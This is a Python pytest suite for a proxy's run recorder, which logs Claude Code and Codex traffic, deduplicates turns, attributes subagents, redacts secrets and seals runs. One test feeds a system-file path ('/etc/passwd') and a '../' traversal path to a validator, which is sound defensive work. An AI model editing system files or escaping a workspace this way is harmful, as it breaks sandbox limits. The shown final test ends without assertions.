"""The run recorder: model traffic (Claude Code and Codex) into a run's timeline, dedup, agents, redaction."""

from __future__ import annotations

import asyncio
import json
import re
import time
from datetime import timedelta
from pathlib import Path
from typing import Any

import aiohttp
import codex_169 as codex
import pytest
from conftest import ProxyUnderTest, make_config, make_definition, seed_session
from fakes import FakeLauncher, FakeUpstream
from shared_data.common import Harness, ModelProvider
from shared_data.launcher import SandboxState
from shared_data.runs import EntryKind, MessagePayload, MessageRole, TimelineEntry

from src.clients.launcher import LauncherClient
from src.clock import from_text, utc_now
from src.config import DEFAULT_UPSTREAMS
from src.observability import proxy_activity
from src.providers import UpstreamCredential
from src.rpc import service as rpc_service
from src.rpc.service import Reservation, assemble
from src.runs import tools, traffic
from src.runs.manager import _entry
from src.runs.rundb import RunDb, RunSealedError, create_run, run_dir
from src.runs.tools import edit_paths
from src.sandbox_facing.recording import Exchange, build_exchange
from src.sandbox_facing.server import SandboxFacingServer
from src.security.redaction import NO_SECRETS, Redactor
from src.store import AsyncStore

SESSION = "session-0001"
RUN = "r" * 8 + "0" * 24
TOOLS = [{"name": "Bash"}, {"name": "Task"}, {"name": "Write"}]


def record_exchange(db: RunDb, exchange: Exchange, redact: Any) -> None:
    """The production path: the proxy parses and redacts (``build_exchange``), the operator records."""
    built = build_exchange(exchange, redact)
    if built is not None:
        whole, blobs = assemble([(Reservation(request=envelope, header=(), run_id="", cost=0), part_blobs)
                                 for envelope, part_blobs in built])  # fmt: skip
        traffic.record_exchange(db, whole, blobs, redact)


@pytest.fixture
def db(tmp_path: Path) -> RunDb:
    create_run(tmp_path, "alpha", RUN)
    opened = RunDb.open(run_dir(tmp_path, "alpha", RUN))
    yield opened  # type: ignore[misc]
    opened.close()


def _sse(events: list[dict[str, Any]]) -> bytes:
    return "".join(f"event: {e['type']}\ndata: {json.dumps(e)}\n\n" for e in events).encode()


def _anthropic_sse(blocks: list[dict[str, Any]]) -> bytes:
    events: list[dict[str, Any]] = [{"type": "message_start", "message": {"model": "claude-test"}}]
    for index, block in enumerate(blocks):
        if block["type"] == "text":
            empty = {"type": "text", "text": ""}
            events.append({"type": "content_block_start", "index": index, "content_block": empty})
            events.append({"type": "content_block_delta", "index": index,
                           "delta": {"type": "text_delta", "text": block["text"]}})  # fmt: skip
        else:
            start = {"type": "tool_use", "id": block["id"], "name": block["name"], "input": {}}
            events.append({"type": "content_block_start", "index": index, "content_block": start})
            delta = {"type": "input_json_delta", "partial_json": json.dumps(block["input"])}
            events.append({"type": "content_block_delta", "index": index, "delta": delta})
    return _sse(events)


def _exchange(request: dict[str, Any], response: bytes | None, *, provider: str = "anthropic",
              harness: Harness = Harness.CLAUDE_CODE, ctype: str = "text/event-stream") -> Exchange:  # fmt: skip
    return Exchange(sandbox="alpha", session_id=SESSION, harness=harness, provider=provider,
                    request_body=json.dumps(request).encode(), request_at=utc_now(), response_type=ctype,
                    response_body=response, response_at=utc_now())  # fmt: skip


def _entries(db: RunDb) -> list[TimelineEntry]:
    return [_entry(RUN, row) for row in db.all("SELECT * FROM entries ORDER BY seq")]


_OPAQUE_SHAPE = re.compile(r"^\[([a-z_]+)\] [\[{\"]")
# What only the model produces: whichever request replays it, it is the model's, never a user message.
_MODEL_OUTPUT = {"reasoning", "compaction", "web_search_call", "file_search_call", "image_generation_call",
                 "code_interpreter_call", "computer_call", "mcp_call", "mcp_list_tools", "shell_call",
                 "apply_patch_call", "thinking", "redacted_thinking", "mcp_tool_use", "server_tool_use"}


def _messages(db: RunDb, agent: str, *, everything: bool = False) -> list[tuple[str, str]]:
    """The agent's conversation; with *everything*, its instructions and opaque items too (fifth review, 6).

    Opaque items are left out by their flag, never by the look of their text, and every call checks them: an opaque
    item of the model's recorded as the user's, or recorded twice, fails here (final review: Codex's replayed
    reasoning came back each turn as a user message)."""
    entries = [e for e in _entries(db) if e.kind is EntryKind.MESSAGE and e.agent_id == agent]
    seen: set[tuple[str, str]] = set()
    for e in entries:
        payload = e.payload
        assert isinstance(payload, MessagePayload)
        shape = _OPAQUE_SHAPE.match(payload.text)
        if payload.opaque:
            assert shape is not None, payload.text[:80]
            if shape.group(1) in _MODEL_OUTPUT:
                assert payload.role is MessageRole.ASSISTANT, payload.text[:80]
            assert (payload.role.value, payload.text) not in seen, f"recorded twice: {payload.text[:80]}"
            seen.add((payload.role.value, payload.text))
    return [(e.payload.role.value, e.payload.text) for e in entries  # type: ignore[union-attr]
            if everything or (e.payload.role is not MessageRole.SYSTEM  # type: ignore[union-attr]
                              and not e.payload.opaque)]  # type: ignore[union-attr]  # fmt: skip


def test_claude_code_traffic_is_deduplicated_and_tool_calls_matched(db: RunDb) -> None:
    hello = {"role": "user", "content": [{"type": "text", "text": "hello"}]}
    reply1 = [{"type": "text", "text": "Let me look."}, {"type": "tool_use", "id": "toolu_1", "name": "Bash",
                                                         "input": {"command": "ls"}}]  # fmt: skip
    turn1 = {"model": "claude-test", "tools": TOOLS, "messages": [hello]}
    record_exchange(db, _exchange(turn1, _anthropic_sse(reply1)), NO_SECRETS)
    result = {"type": "tool_result", "tool_use_id": "toolu_1", "content": "a.txt\nb.txt"}
    result1 = {"role": "user", "content": [result]}
    turn2 = {"model": "claude-test", "tools": TOOLS,
             "messages": [hello, {"role": "assistant", "content": reply1}, result1]}  # fmt: skip
    reply2 = [{"type": "text", "text": "Two files."}]
    record_exchange(db, _exchange(turn2, _anthropic_sse(reply2)), NO_SECRETS)
    record_exchange(db, _exchange(turn2, None), NO_SECRETS)  # a retry re-sends the same history: nothing new
    cont = {"role": "user", "content": "continue"}
    turn3 = {"model": "claude-test", "tools": TOOLS, "messages": [*turn2["messages"],  # type: ignore[misc]
             {"role": "assistant", "content": reply2}, cont]}  # fmt: skip
    record_exchange(db, _exchange(turn3, None), NO_SECRETS)
    turn4 = {"model": "claude-test", "tools": TOOLS, "messages": [*turn3["messages"],  # type: ignore[misc]
             {"role": "assistant", "content": "ok"}, cont]}  # fmt: skip
    record_exchange(db, _exchange(turn4, None), NO_SECRETS)

    assert _messages(db, SESSION) == [("user", "hello"), ("assistant", "Let me look."), ("assistant", "Two files."),
                                      ("user", "continue"), ("assistant", "ok"), ("user", "continue")]  # fmt: skip
    entries = _entries(db)
    calls = [e for e in entries if e.kind is EntryKind.TOOL_CALL]
    results = [e for e in entries if e.kind is EntryKind.TOOL_RESULT]
    assert len(calls) == 1 and json.loads(calls[0].payload.input) == {"command": "ls"}  # type: ignore[union-attr]
    assert len(results) == 1 and results[0].payload.tool_use_id == "toolu_1"  # type: ignore[union-attr]
    assert db.read_blob(results[0].payload.content_hash) == b"a.txt\nb.txt"  # type: ignore[union-attr]
    assert results[0].payload.preview == "a.txt\nb.txt" and results[0].payload.format == "text"  # type: ignore[union-attr]
    assert all(e.agent_id == SESSION for e in entries)
    agents = db.all("SELECT * FROM agents")
    assert [(a["agent_id"], a["role"]) for a in agents] == [(SESSION, "session")]


def test_restart_keeps_the_dedup_state(db: RunDb, tmp_path: Path) -> None:
    turn = {"tools": TOOLS, "messages": [{"role": "user", "content": "hello"}]}
    record_exchange(db, _exchange(turn, _anthropic_sse([{"type": "text", "text": "hi"}])), NO_SECRETS)
    fresh = RunDb.open(run_dir(tmp_path, "alpha", RUN))  # what a restarted sandbox-facing process would open
    try:
        again = {"tools": TOOLS, "messages": [*turn["messages"], {"role": "assistant", "content": "hi"}]}
        record_exchange(fresh, _exchange(again, None), NO_SECRETS)
    finally:
        fresh.close()
    assert _messages(db, SESSION) == [("user", "hello"), ("assistant", "hi")]


def test_subagents_utility_requests_and_compaction(db: RunDb) -> None:
    hello = {"role": "user", "content": "find the TODOs"}
    spawn = [{"type": "tool_use", "id": "toolu_task", "name": "Task",
              "input": {"description": "find", "prompt": "Find TODOs in a.txt", "subagent_type": "Explore"}}]
    record_exchange(db, _exchange({"tools": TOOLS, "messages": [hello]}, _anthropic_sse(spawn)), NO_SECRETS)
    # The subagent's own stream: its first message carries the Task prompt (after a reminder block).
    sub_first = {"role": "user", "content": [{"type": "text", "text": "<system-reminder>x</system-reminder>"},
                                             {"type": "text", "text": "Find TODOs in a.txt"}]}  # fmt: skip
    sub = {"tools": [{"name": "Read"}, {"name": "Grep"}], "messages": [sub_first]}
    record_exchange(db, _exchange(sub, json.dumps({"content": [{"type": "text", "text": "Found 2."}]}).encode(),
                                  ctype="application/json"), NO_SECRETS)  # fmt: skip
    # A tool-less side request (a title) goes to the session's utility agent.
    title = {"messages": [{"role": "user", "content": "Write a 5-word title"}], "max_tokens": 20}
    record_exchange(db, _exchange(title, _anthropic_sse([{"type": "text", "text": "TODO hunt"}])), NO_SECRETS)
    # The parent receives the subagent's answer as the Task result: the subagent ends.
    back = {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "toolu_task", "content": "Found 2."}]}
    record_exchange(db, _exchange({"tools": TOOLS, "messages": [hello, {"role": "assistant", "content": spawn}, back]},
                                  _anthropic_sse([{"type": "text", "text": "Done."}])), NO_SECRETS)  # fmt: skip
    # A compaction restarts the main conversation with a new first message and the same tools.
    compacted = {"tools": TOOLS, "messages": [{"role": "user", "content": "Summary: TODOs found."},
                                              {"role": "user", "content": "go on"}]}  # fmt: skip
    record_exchange(db, _exchange(compacted, None), NO_SECRETS)

    agents = {a["role"]: a for a in db.all("SELECT * FROM agents")}
    subagent, utility = agents["subagent"], agents["utility"]
    assert subagent["parent_agent_id"] == SESSION and subagent["parent_tool_use_id"] == "toolu_task"
    assert subagent["link"] == "inferred" and subagent["label"] == "Explore"
    assert subagent["ended_at"] is not None and subagent["result_tool_use_id"] == "toolu_task"
    assert utility["parent_agent_id"] == SESSION
    assert _messages(db, subagent["agent_id"]) == [
        ("user", "<system-reminder>x</system-reminder>"), ("user", "Find TODOs in a.txt"), ("assistant", "Found 2.")
    ]
    assert _messages(db, utility["agent_id"]) == [("user", "Write a 5-word title"), ("assistant", "TODO hunt")]
    assert _messages(db, SESSION)[-3:] == [("assistant", "Done."), ("user", "Summary: TODOs found."), ("user", "go on")]
    kinds = [(e.kind, e.agent_id) for e in _entries(db) if e.kind in (EntryKind.AGENT_STARTED, EntryKind.AGENT_ENDED)]
    assert kinds == [(EntryKind.AGENT_STARTED, subagent["agent_id"]), (EntryKind.AGENT_STARTED, utility["agent_id"]),
                     (EntryKind.AGENT_ENDED, subagent["agent_id"])]  # fmt: skip
    ended = next(e for e in _entries(db) if e.kind is EntryKind.AGENT_ENDED)
    assert ended.payload.result_tool_use_id == "toolu_task"  # type: ignore[union-attr]


def test_codex_responses_traffic(db: RunDb) -> None:
    patch = ("*** Begin Patch\n*** Update File: src/app.py\n@@\n-a\n+b\n"
             "*** Add File: /workspace/new.txt\n+x\n*** End Patch")
    first = {"model": "gpt-test", "prompt_cache_key": "thread-1", "tools": [{"type": "function", "name": "shell"},
             {"type": "custom", "name": "apply_patch"}], "input": [
        {"type": "message", "role": "developer", "content": [{"type": "input_text", "text": "sandbox rules"}]},
        {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "fix the bug"}]},
    ]}  # fmt: skip
    call = {"type": "custom_tool_call", "call_id": "call_p", "name": "apply_patch", "input": patch}
    shell = {"type": "function_call", "call_id": "call_s", "name": "shell", "arguments": '{"command": ["ls"]}'}
    response = _sse([
        {"type": "response.created", "response": {"model": "gpt-test"}},
        {"type": "response.output_item.done", "item": {"type": "reasoning", "summary": []}},
        {"type": "response.output_item.done", "item": {"type": "message", "role": "assistant",
                                                       "content": [{"type": "output_text", "text": "Patching."}]}},
        {"type": "response.output_item.done", "item": call},
        {"type": "response.output_item.done", "item": shell},
    ])  # fmt: skip
    record_exchange(db, _exchange(first, response, provider="openai", harness=Harness.CODEX), NO_SECRETS)
    second = {**first, "input": [*first["input"], {"type": "message", "role": "assistant",  # type: ignore[list-item]
              "content": [{"type": "output_text", "text": "Patching."}]}, call, shell,
              {"type": "custom_tool_call_output", "call_id": "call_p", "output": "Success."},
              {"type": "function_call_output", "call_id": "call_s", "output": "src\nnew.txt"}]}  # fmt: skip
    record_exchange(db, _exchange(second, None, provider="openai", harness=Harness.CODEX), NO_SECRETS)

    assert _messages(db, SESSION) == [("user", "fix the bug"), ("assistant", "Patching.")]
    entries = _entries(db)
    calls = {e.payload.tool_use_id: e.payload for e in entries if e.kind is EntryKind.TOOL_CALL}  # type: ignore[union-attr]
    assert set(calls) == {"call_p", "call_s"}
    assert calls["call_p"].paths == ("src/app.py", "new.txt")  # type: ignore[union-attr]
    assert json.loads(calls["call_s"].input) == {"command": ["ls"]}  # type: ignore[union-attr]
    results = [e.payload.tool_use_id for e in entries if e.kind is EntryKind.TOOL_RESULT]  # type: ignore[union-attr]
    assert results == ["call_p", "call_s"]
    paths = [(r["path"], r["tool_use_id"]) for r in db.all("SELECT * FROM tool_paths ORDER BY path")]
    assert paths == [("new.txt", "call_p"), ("src/app.py", "call_p")]


def test_redaction_is_applied_before_writing(db: RunDb, tmp_path: Path) -> None:
    redact = Redactor(literals=["hunter2-secret"], env_vars=["DB_PASSWORD"])
    turn = {"tools": TOOLS, "messages": [
        {"role": "user", "content": "the password is hunter2-secret"},
        {"role": "assistant", "content": [{"type": "tool_use", "id": "t1", "name": "Bash",
                                           "input": {"command": "export DB_PASSWORD=abc123"}}]},
        {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "t1",
                                      "content": [{"type": "text", "text": "echo hunter2-secret"}]}]},
    ]}  # fmt: skip
    record_exchange(db, _exchange(turn, _anthropic_sse([{"type": "text", "text": "hunter2-secret noted"}])), redact)
    stored = json.dumps([dict(r) for r in db.all("SELECT * FROM entries")])
    blobs = b"".join(db.read_blob(p.name) or b"" for p in (db.root / "blobs").rglob("*") if p.is_file())
    for leaked in ("hunter2-secret", "abc123"):
        assert leaked not in stored and leaked.encode() not in blobs
    assert "[REDACTED]" in stored and b"[REDACTED]" in blobs
    result = next(e for e in _entries(db) if e.kind is EntryKind.TOOL_RESULT)
    assert result.payload.format == "json"  # type: ignore[union-attr]
    assert json.loads(db.read_blob(result.payload.content_hash) or b"") == [  # type: ignore[union-attr]
        {"type": "text", "text": "echo [REDACTED]"}]


def test_sealed_run_refuses_writes(db: RunDb) -> None:
    record_exchange(db, _exchange({"tools": TOOLS, "messages": [{"role": "user", "content": "x"}]}, None), NO_SECRETS)
    digest = db.seal(at="2026-11-16T00:00:00.000000+00:00")
    assert digest == db.digest() and db.seal(at="later") == digest
    with pytest.raises(RunSealedError):
        record_exchange(db, _exchange({"tools": TOOLS, "messages": [{"role": "user", "content": "y"}]}, None),
                        NO_SECRETS)  # fmt: skip
    with pytest.raises(Exception):
        db.conn.execute("DELETE FROM entries")


def test_edit_paths() -> None:
    assert edit_paths("Write", {"file_path": "/workspace/a/b.py"}) == ("a/b.py",)
    assert edit_paths("Edit", {"file_path": "/etc/passwd"}) == ()
    assert edit_paths("Write", {"file_path": "/workspace/../etc/x"}) == ()
    assert edit_paths("shell", {"command": ["apply_patch", "*** Update File: x.txt\n"]}) == ("x.txt",)
    assert edit_paths("Bash", {"command": "echo hi > a.txt"}) == ()


# -- through the model proxy ---------------------------------------------------------------------


@pytest.fixture
async def server(tmp_path: Path, store: AsyncStore, launcher: FakeLauncher, upstream: FakeUpstream):
    config = make_config(tmp_path, upstreams={**DEFAULT_UPSTREAMS, ModelProvider.ANTHROPIC: upstream.url})
    srv = ProxyUnderTest(
        config, credentials={ModelProvider.ANTHROPIC: UpstreamCredential(ModelProvider.ANTHROPIC, "oauth", "sk-x")},
        launcher=LauncherClient(launcher.socket_path),
    )  # fmt: skip
    await srv.start()
    yield srv
    await srv.stop()


async def _live_run(store: AsyncStore, config_runs: Path) -> str:
    definition = make_definition()
    create_run(config_runs, "alpha", RUN)
    await store.run(lambda s: s.record_sandbox_started(
        "alpha", definition, definition_sha256="0" * 64, state=SandboxState.RUNNING, at=utc_now(), run_id=RUN
    ))
    return await seed_session(store, definition, started=False)


async def _post(server: SandboxFacingServer, token: str, body: dict[str, Any]) -> int:
    async with aiohttp.ClientSession() as http:
        async with http.post(f"http://127.0.0.1:{server.port}/proxy/anthropic/v1/messages", json=body,
                             headers={"authorization": f"Bearer {token}"}) as resp:  # fmt: skip
            await resp.read()
            return resp.status


async def test_proxied_traffic_is_recorded(server: SandboxFacingServer, store: AsyncStore, tmp_path: Path) -> None:
    token = await _live_run(store, server.config.runs_dir)
    assert await _post(server, token, {"tools": TOOLS, "messages": [{"role": "user", "content": "hi there"}]}) == 200
    assert server.ctx is not None and isinstance(server, ProxyUnderTest) and server.operator is not None
    await server.ctx.recorder.flush()  # the proxy delivered it over the RPC ...
    await server.operator.recorder.flush()  # ... and the operator wrote it
    db = RunDb.open(run_dir(server.config.runs_dir, "alpha", RUN))
    try:
        assert _messages(db, SESSION) == [("user", "hi there"), ("assistant", "hello from upstream")]
    finally:
        db.close()


async def test_a_slow_recorder_does_not_slow_the_proxy(server: SandboxFacingServer, store: AsyncStore,
                                                        monkeypatch: pytest.MonkeyPatch) -> None:  # fmt: skip
    token = await _live_run(store, server.config.runs_dir)
    real = traffic.record_exchange

    def slow(db: RunDb, exchange: Any, blobs: Any, redact: Any) -> None:
        time.sleep(1.0)
        real(db, exchange, blobs, redact)

    monkeypatch.setattr(rpc_service, "record_exchange", slow)
    started = time.perf_counter()
    for index in range(3):
        body = {"tools": TOOLS, "messages": [{"role": "user", "content": f"q{index}"}]}
        assert await _post(server, token, body) == 200
    assert time.perf_counter() - started < 1.5  # three requests while the recorder needs 3 s
    assert server.ctx is not None and isinstance(server, ProxyUnderTest) and server.operator is not None
    await asyncio.wait_for(server.ctx.recorder.flush(), 10)
    await asyncio.wait_for(server.operator.recorder.flush(), 10)
    db = RunDb.open(run_dir(server.config.runs_dir, "alpha", RUN))
    try:
        assert [t for r, t in _messages(db, SESSION) if r == "user"] == ["q0", "q1", "q2"]
    finally:
        db.close()


# -- shapes from a real run (Claude Code 2.1.325, Codex 0.169.0) ---------------------------------------------


CODEX_TOOLS = [{"type": "function", "name": "exec_command"}, {"type": "custom", "name": "apply_patch"}]


def _agents(db: RunDb) -> dict[str, list[Any]]:
    out: dict[str, list[Any]] = {}
    for row in db.all("SELECT * FROM agents ORDER BY rowid"):
        out.setdefault(row["role"], []).append(row)
    return out


def _json_reply(*items: dict[str, Any]) -> bytes:
    return json.dumps({"output": list(items)}).encode()


def _codex_text(role: str, text: str) -> dict[str, Any]:
    part = "output_text" if role == "assistant" else "input_text"
    return {"type": "message", "role": role, "content": [{"type": part, "text": text}]}


def test_codex_title_request_does_not_capture_the_main_conversation(db: RunDb) -> None:
    """Codex sends a tool-less title request with the main conversation's prompt_cache_key first."""
    user = _codex_text("user", "fix the bug")
    title = {"model": "gpt-test", "prompt_cache_key": "thread-1",
             "input": [{"type": "message", "role": "developer", "content": "Write a title."}, user]}  # fmt: skip
    record_exchange(db, _exchange(title, _json_reply(_codex_text("assistant", "Fix bug")), provider="openai",
                                  harness=Harness.CODEX, ctype="application/json"), NO_SECRETS)  # fmt: skip
    main = {"model": "gpt-test", "prompt_cache_key": "thread-1", "tools": CODEX_TOOLS, "input": [user]}
    record_exchange(db, _exchange(main, _json_reply(_codex_text("assistant", "On it.")), provider="openai",
                                  harness=Harness.CODEX, ctype="application/json"), NO_SECRETS)  # fmt: skip
    turn2 = {**main, "input": [user, _codex_text("assistant", "On it."), _codex_text("user", "and the tests")]}
    record_exchange(db, _exchange(turn2, None, provider="openai", harness=Harness.CODEX), NO_SECRETS)

    utility = _agents(db)["utility"][0]["agent_id"]
    assert _messages(db, SESSION) == [("user", "fix the bug"), ("assistant", "On it."), ("user", "and the tests")]
    assert _messages(db, utility) == [("user", "fix the bug"), ("assistant", "Fix bug")]
    assert "subagent" not in _agents(db)


def test_claude_code_away_recap_goes_to_the_utility_agent(db: RunDb) -> None:
    hello = {"role": "user", "content": "build the thing"}
    reply = {"role": "assistant", "content": "Built."}
    record_exchange(db, _exchange({"tools": TOOLS, "messages": [hello]},
                                  _anthropic_sse([{"type": "text", "text": "Built."}])), NO_SECRETS)  # fmt: skip
    recap_text = "The user stepped away and is coming back. Recap what happened in one line."
    recap = {"role": "user", "content": [{"type": "text", "text": "<system-reminder>r</system-reminder>"},
                                         {"type": "text", "text": recap_text}]}  # fmt: skip
    record_exchange(db, _exchange({"tools": TOOLS, "messages": [hello, reply, recap]},
                                  _anthropic_sse([{"type": "text", "text": "You built the thing."}])),
                    NO_SECRETS)  # fmt: skip

    utility = _agents(db)["utility"][0]["agent_id"]
    assert _messages(db, SESSION) == [("user", "build the thing"), ("assistant", "Built.")]
    assert _messages(db, utility) == [("user", "<system-reminder>r</system-reminder>"), ("user", recap_text),
                                      ("assistant", "You built the thing.")]  # fmt: skip


def test_background_subagent_ends_with_subagent_handback(db: RunDb) -> None:
    """Current Claude Code: the Agent call's result arrives at once; the subagent hands back with a tool call."""
    hello = {"role": "user", "content": "survey the repo"}
    spawn = [{"type": "tool_use", "id": "toolu_agent", "name": "Agent",
              "input": {"description": "survey", "prompt": "List the modules in src/", "subagent_type": "Explore"}}]
    record_exchange(db, _exchange({"tools": TOOLS, "messages": [hello]}, _anthropic_sse(spawn)), NO_SECRETS)
    sub_tools = [{"name": "Read"}, {"name": "SubagentHandback"}]
    sub_first = {"role": "user", "content": "List the modules in src/"}
    record_exchange(db, _exchange({"tools": sub_tools, "messages": [sub_first]},
                                  _anthropic_sse([{"type": "text", "text": "Looking."}])), NO_SECRETS)  # fmt: skip
    started = {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "toolu_agent",
                                            "content": "Subagent started in the background."}]}  # fmt: skip
    history = [hello, {"role": "assistant", "content": spawn}, started]
    record_exchange(db, _exchange({"tools": TOOLS, "messages": history},
                                  _anthropic_sse([{"type": "text", "text": "Waiting."}])), NO_SECRETS)  # fmt: skip
    assert _agents(db)["subagent"][0]["ended_at"] is None  # "started" is not its answer
    handback = [{"type": "tool_use", "id": "toolu_hb", "name": "SubagentHandback",
                 "input": {"message": "Modules: a, b and c."}}]
    sub_history = [sub_first, {"role": "assistant", "content": "Looking."}, {"role": "user", "content": "go on"}]
    record_exchange(db, _exchange({"tools": sub_tools, "messages": sub_history}, _anthropic_sse(handback)),
                    NO_SECRETS)  # fmt: skip
    delivered = {"role": "user", "content": "Another Claude session sent a message:\nModules: a, b and c."}
    history += [{"role": "assistant", "content": "Waiting."}, delivered]
    record_exchange(db, _exchange({"tools": TOOLS, "messages": history}, None), NO_SECRETS)

    sub = _agents(db)["subagent"][0]
    assert sub["parent_tool_use_id"] == "toolu_agent" and sub["parent_agent_id"] == SESSION
    assert sub["handback_tool_use_id"] == "toolu_hb" and sub["result_tool_use_id"] is None
    ended = [e for e in _entries(db) if e.kind is EntryKind.AGENT_ENDED]
    assert len(ended) == 1 and ended[0].agent_id == sub["agent_id"]
    assert ended[0].payload.handback_tool_use_id == "toolu_hb"  # type: ignore[union-attr]
    message = next(e for e in _entries(db) if e.kind is EntryKind.MESSAGE and e.agent_id == SESSION
                   and e.payload.text.startswith("Another Claude"))  # type: ignore[union-attr]  # fmt: skip
    assert message.payload.from_agent_id == sub["agent_id"]  # type: ignore[union-attr]


def test_shell_calls_are_kept_for_attribution(db: RunDb) -> None:
    calls = [{"type": "tool_use", "id": "toolu_b", "name": "Bash",
              "input": {"command": "sed -i s/a/b/ src/app.py && git commit -am fix"}}]
    record_exchange(db, _exchange({"tools": TOOLS, "messages": [{"role": "user", "content": "go"}]},
                                  _anthropic_sse(calls)), NO_SECRETS)  # fmt: skip
    codex = {"prompt_cache_key": "t", "tools": CODEX_TOOLS, "input": [_codex_text("user", "x")]}
    exec_call = {"type": "function_call", "call_id": "call_e", "name": "exec_command",
                 "arguments": '{"cmd": "echo hi > notes.txt"}'}
    record_exchange(db, Exchange(sandbox="alpha", session_id="session-0002", harness=Harness.CODEX,
                                 provider="openai", request_body=json.dumps(codex).encode(), request_at=utc_now(),
                                 response_type="application/json", response_body=_json_reply(exec_call),
                                 response_at=utc_now()), NO_SECRETS)  # fmt: skip
    rows = [(r["agent_id"], r["tool_use_id"], r["command"]) for r in db.all("SELECT * FROM shell_calls ORDER BY at")]
    assert rows == [(SESSION, "toolu_b", "sed -i s/a/b/ src/app.py && git commit -am fix"),
                    ("session-0002", "call_e", "echo hi > notes.txt")]  # fmt: skip


# -- Codex 0.169: tools only in additional_tools, code mode, a title thread of its own -----------------------------


def test_codex_169_title_request_first_then_main_turns(db: RunDb) -> None:
    """The real run's order: the title thread's request comes first; the main conversation is the session agent's."""
    record_exchange(db, codex.exchange(SESSION, codex.title_request(),
                                       _json_reply(codex.text("assistant", '{"title":"Append note"}')),
                                       ctype="application/json"), NO_SECRETS)  # fmt: skip
    env = codex.text("user", "<environment_context>\n  <cwd>/workspace</cwd>\n</environment_context>")
    note, done = codex.text("assistant", "I'll append it."), codex.text("assistant", "Appended it to notes.md.")
    commit = codex.text("user", "commit your change with message 'test'.")
    turns: list[tuple[list[dict[str, Any]], list[dict[str, Any]]]] = [
        ([env, codex.text("user", codex.PROMPT)], [note, codex.exec_call("call_1", codex.EXEC_LIST)]),
        ([codex.script_output("call_1", "/workspace\nnotes.md\n")], [codex.exec_call("call_2", codex.EXEC_APPEND)]),
        ([codex.script_output("call_2", "")], [done]),
        ([commit], [codex.exec_call("call_3", codex.EXEC_COMMIT)]),
        ([codex.script_output("call_3", "[main f409167] test")], [codex.text("assistant", "Committed.")]),
    ]  # fmt: skip
    history: list[dict[str, Any]] = []
    for sent, answer in turns:
        history += sent
        record_exchange(db, codex.exchange(SESSION, codex.request(*history), codex.sse(*answer)), NO_SECRETS)
        history += answer

    agents = _agents(db)
    assert set(agents) == {"session", "utility"}
    utility = agents["utility"][0]["agent_id"]
    assert _messages(db, utility) == [("user", codex.TITLE_PROMPT), ("assistant", '{"title":"Append note"}')]
    assert _messages(db, SESSION) == [
        ("user", env["content"][0]["text"]), ("user", codex.PROMPT), ("assistant", "I'll append it."),
        ("assistant", "Appended it to notes.md."), ("user", "commit your change with message 'test'."),
        ("assistant", "Committed."),
    ]  # fmt: skip
    entries = _entries(db)
    calls = [e for e in entries if e.kind is EntryKind.TOOL_CALL]
    assert [(e.agent_id, e.payload.tool_use_id, e.payload.name) for e in calls] == [  # type: ignore[union-attr]
        (SESSION, "call_1", "exec"), (SESSION, "call_2", "exec"), (SESSION, "call_3", "exec")]
    assert json.loads(calls[1].payload.input) == codex.EXEC_APPEND  # type: ignore[union-attr]  # the full script
    results = [(e.agent_id, e.payload.tool_use_id) for e in entries if e.kind is EntryKind.TOOL_RESULT]  # type: ignore[union-attr]
    assert results == [(SESSION, "call_1"), (SESSION, "call_2"), (SESSION, "call_3")]
    assert [r["agent_id"] for r in db.all("SELECT * FROM streams")] == [SESSION]
    shells = {r["tool_use_id"]: (r["agent_id"], r["command"]) for r in db.all("SELECT * FROM shell_calls")}
    assert shells["call_1"] == (SESSION, "pwd; rg --files -g 'notes.md'")
    assert shells["call_2"][0] == SESSION and "p = Path('/workspace/notes.md')\n" in shells["call_2"][1]
    assert "subprocess.run(['git', 'commit', '-m', 'test'], check=True)" in shells["call_3"][1]


def test_codex_169_spawned_threads_are_subagents(db: RunDb) -> None:
    """The operator's run: two spawn_agent threads in parallel, wait_agent, their answers delivered to the parent.

    Every thread sends the same prompt_cache_key; each spawned thread's requests repeat the parent's prompt (a
    forked history) before its encrypted task. Until the recorder read client_metadata, all of it went to the
    session agent and no subagent was created.
    """
    start = utc_now()

    def send(body: dict[str, Any], *answer: dict[str, Any], second: int) -> None:
        record_exchange(db, codex.exchange(SESSION, body, codex.sse(*answer), at=start + timedelta(seconds=second)),
                        NO_SECRETS)  # fmt: skip

    prompt = codex.text("user", "Summarize the Python code and the docs, in parallel.")
    plan = codex.text("assistant", "I'll split this between two agents.")
    spawns = [codex.spawn_call("call_s1", "python_summary"), codex.spawn_call("call_s2", "docs_summary")]
    parent: list[dict[str, Any]] = [prompt]
    send(codex.thread_request(*parent), plan, *spawns, second=0)
    parent += [plan, *spawns, codex.call_output("call_s1", {"task_name": "/root/python_summary", "nickname": "Euclid"}),
               codex.call_output("call_s2", {"task_name": "/root/docs_summary", "nickname": "Ada"})]  # fmt: skip
    send(codex.thread_request(*parent), codex.wait_call("call_w1"), second=2)
    parent.append(codex.wait_call("call_w1"))

    threads = {"python_summary": "019a0000-0000-7000-8000-00000000000a",
               "docs_summary": "019a0000-0000-7000-8000-00000000000b"}
    scripts = {"python_summary": "text(await tools.exec_command({cmd: \"rg --files -g '*.py'\"}));",
               "docs_summary": "text(await tools.exec_command({cmd: \"ls docs\"}));"}
    answers = {"python_summary": "Python: 3 modules.", "docs_summary": "Docs: a README only."}
    histories: dict[str, list[dict[str, Any]]] = {}
    for n, task in enumerate(threads):  # both threads run at once
        path = f"/root/{task}"
        histories[task] = [prompt, codex.task_message("/root", path)]
        call = codex.exec_call(f"call_{task}", scripts[task])
        send(codex.thread_request(*histories[task], thread_id=threads[task], parent=codex.ROOT_THREAD, path=path),
             call, second=4 + 2 * n)  # fmt: skip
        histories[task] += [call, codex.script_output(f"call_{task}", "ok")]
    for n, task in enumerate(threads):
        send(codex.thread_request(*histories[task], thread_id=threads[task], parent=codex.ROOT_THREAD,
                                  path=f"/root/{task}"), codex.text("assistant", answers[task]), second=8 + 2 * n)
    parent += [codex.call_output("call_w1", {"message": "Wait completed.", "timed_out": False}),
               codex.final_answer("/root/python_summary", "/root", answers["python_summary"])]  # fmt: skip
    send(codex.thread_request(*parent), codex.wait_call("call_w2"), second=12)
    waited = codex.call_output("call_w2", {"message": "Wait completed.", "timed_out": False})
    parent += [codex.wait_call("call_w2"), waited,
               codex.final_answer("/root/docs_summary", "/root", answers["docs_summary"])]  # fmt: skip
